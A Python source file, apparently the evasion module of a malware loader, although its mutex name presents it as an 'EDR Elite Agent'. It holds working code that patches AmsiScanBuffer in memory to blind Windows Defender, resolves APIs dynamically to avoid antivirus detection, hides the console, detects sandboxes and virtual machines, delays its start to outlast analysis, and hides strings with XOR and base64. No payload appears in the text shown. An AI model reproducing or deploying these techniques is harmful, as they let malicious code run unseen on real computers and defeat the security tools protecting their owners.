import ctypes
import win32gui
import win32console
import os
import sys
import time
import random
import psutil
import base64
import platform

def amsi_bypass():
    """
    Bypasses AMSI (Antimalware Scan Interface) by patching amsi.dll in memory.
    This prevents Windows Defender from scanning our script's activity.
    """
    try:
        # Check if we're on 64-bit or 32-bit to use the correct patch
        is_64bit = sys.maxsize > 2**32
        
        # Patch bytes for AmsiScanBuffer (Return AMSI_RESULT_CLEAN)
        if is_64bit:
            # mov eax, 0x80070057; ret
            patch = bytearray([0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3])
        else:
            # mov eax, 0x80070057; ret 18
            patch = bytearray([0xB8, 0x57, 0x00, 0x07, 0x80, 0xC2, 0x18, 0x00])

        # Load amsi.dll and find AmsiScanBuffer
        amsi = ctypes.windll.amsi
        addr = amsi.AmsiScanBuffer
        
        # Change memory protection to PAGE_EXECUTE_READWRITE (0x40)
        old_protect = ctypes.c_ulong()
        ctypes.windll.kernel32.VirtualProtect(
            ctypes.c_void_p(addr), 
            len(patch), 
            0x40, 
            ctypes.byref(old_protect)
        )
        
        # Apply the patch
        ctypes.memmove(addr, bytes(patch), len(patch))
        
        # Restore old protection
        ctypes.windll.kernel32.VirtualProtect(
            ctypes.c_void_p(addr), 
            len(patch), 
            old_protect, 
            ctypes.byref(old_protect)
        )
        return True
    except Exception:
        return False

def dynamic_load_api(dll_name, function_name, argtypes=None, restype=None):
    """
    Dynamically loads a Windows API function from a DLL at runtime.
    This avoids static imports that are easily flagged by AV.
    """
    try:
        dll = ctypes.windll.LoadLibrary(dll_name)
        func = getattr(dll, function_name)
        if argtypes: func.argtypes = argtypes
        if restype: func.restype = restype
        return func
    except Exception:
        return None

def hide_console():
    """Hides the console window immediately using dynamic API loading."""
    try:
        # Dynamically load Kernel32 and User32 functions
        get_console_window = dynamic_load_api("kernel32", "GetConsoleWindow", restype=ctypes.c_void_p)
        show_window = dynamic_load_api("user32", "ShowWindow", [ctypes.c_void_p, ctypes.c_int], ctypes.c_bool)
        free_console = dynamic_load_api("kernel32", "FreeConsole", restype=ctypes.c_bool)

        window = get_console_window()
        if window:
            show_window(window, 0) # SW_HIDE = 0
            free_console()
    except Exception: pass

def is_already_running(mutex_name="Global\\EDR_Elite_Agent_Mutex"):
    """Mutex singleton to prevent multiple instances (Dynamic Loading)."""
    try:
        # Dynamically load CreateMutexW and GetLastError
        create_mutex = dynamic_load_api("kernel32", "CreateMutexW", [ctypes.c_void_p, ctypes.c_bool, ctypes.c_wchar_p], ctypes.c_void_p)
        get_last_error = dynamic_load_api("kernel32", "GetLastError", restype=ctypes.c_uint)
        
        mutex = create_mutex(None, False, mutex_name)
        if get_last_error() == 183: # ERROR_ALREADY_EXISTS = 183
            return True
        return False
    except Exception: return False

def check_hardware_stealth():
    """
    Advanced AV Sandbox evasion. 
    Checks if the machine has 'real' hardware specs.
    Sandboxes often have low RAM, few cores, and small disks.
    """
    # 1. Check RAM (Most sandboxes have < 4GB)
    total_ram = psutil.virtual_memory().total / (1024**3)
    if total_ram < 4.0: return True

    # 2. Check CPU Cores (Sandboxes often have 1 or 2)
    if os.cpu_count() < 2: return True

    # 3. Check Disk Size (Sandboxes often have < 60GB)
    total_disk = psutil.disk_usage('C:').total / (1024**3)
    if total_disk < 60.0: return True

    return False

def check_vm():
    """Checks for common VM artifacts."""
    vm_artifacts = [
        r"C:\windows\System32\Drivers\Vmmouse.sys",
        r"C:\windows\System32\Drivers\vboxguest.sys",
        r"C:\windows\System32\Drivers\vboxmouse.sys",
        r"C:\windows\System32\Drivers\VBoxGuest.sys",
    ]
    for artifact in vm_artifacts:
        if os.path.exists(artifact): return True
    return False

def execution_jitter():
    """
    Introduces a random delay (Jitter) before starting activity.
    Bypasses simple sandbox analysis that times out after 30-60 seconds.
    """
    delay = random.randint(15, 45)
    time.sleep(delay)

def decrypt_string(encoded_str, key="ELITE_EDR_KEY_2024"):
    """
    Advanced XOR-based decryption for sensitive strings.
    Bypasses simple static analysis and string detection.
    """
    try:
        # Step 1: Reverse Base64
        decoded_bytes = base64.b64decode(encoded_str[::-1])
        # Step 2: XOR decryption
        decrypted = "".join(chr(b ^ ord(key[i % len(key)])) for i, b in enumerate(decoded_bytes))
        return decrypted
    except Exception: return ""

def encrypt_string(plain_str, key="ELITE_EDR_KEY_2024"):
    """Utility to generate XOR-obfuscated strings for the developer."""
    # Step 1: XOR encryption
    xor_bytes = bytearray(ord(c) ^ ord(key[i % len(key)]) for i, c in enumerate(plain_str))
    # Step 2: Base64 reverse
    return base64.b64encode(xor_bytes).decode()[::-1]
